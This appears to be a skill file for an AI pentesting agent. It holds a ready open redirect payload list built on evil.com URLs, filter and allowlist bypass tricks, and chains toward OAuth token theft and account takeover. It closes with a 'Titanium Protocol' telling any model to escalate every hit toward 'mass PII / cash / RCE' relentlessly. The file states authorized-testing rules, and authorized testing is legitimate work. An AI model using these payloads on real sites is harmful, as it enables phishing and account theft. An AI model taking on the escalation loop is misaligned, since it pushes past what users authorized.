---
name: payload-open-redirect
description: "Open Redirect Payload Playbook — ready payload playbook (encodings, WAF bypasses, context tricks). Use when probing for Open Redirect and verifying injection points."
---

# Open Redirect Payload Playbook

**ID:** PAYLOAD-open-redirect  ·  **Category:** payload  ·  **Tags:** payload, redirect, url, client-side

**Tags:** redirect, url, client-side

**Common parameters:** `next, url, redirect, redirect_uri, return, returnUrl, callback, continue, dest, destination, target, to, r, u, link, goto, checkout_url, success_url, cancel_url`.

**Payload patterns**
```
//evil.com
/\evil.com
/\evil.com/
https://evil.com
https://expected.com@evil.com
https://evil.com?expected.com
https://expected.com.evil.com
https://evil.com%2f.expected.com
///evil.com
////evil.com
https:%2f%2fevil.com
https://evil.com/%0d%0a
java\tscript:alert(1)
```

**Bypass ideas:** `@` userinfo, backslashes normalized by browsers, unicode/fullwidth dots, dot-segment `/..//evil.com`, scheme-relative, data URI, allowlist substring (`evil.com` in `expected.com.evil.com` or query `?x=expected.com`), double URL encoding, whitespace/control chars.

**Impact chaining:** OAuth redirect_uri → token theft; password reset → account takeover; email verification; SSO; SSRF via redirect.

**Validation:** demonstrate redirect Location to a domain you control (e.g. `https://example.org`). Avoid phishing content.


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
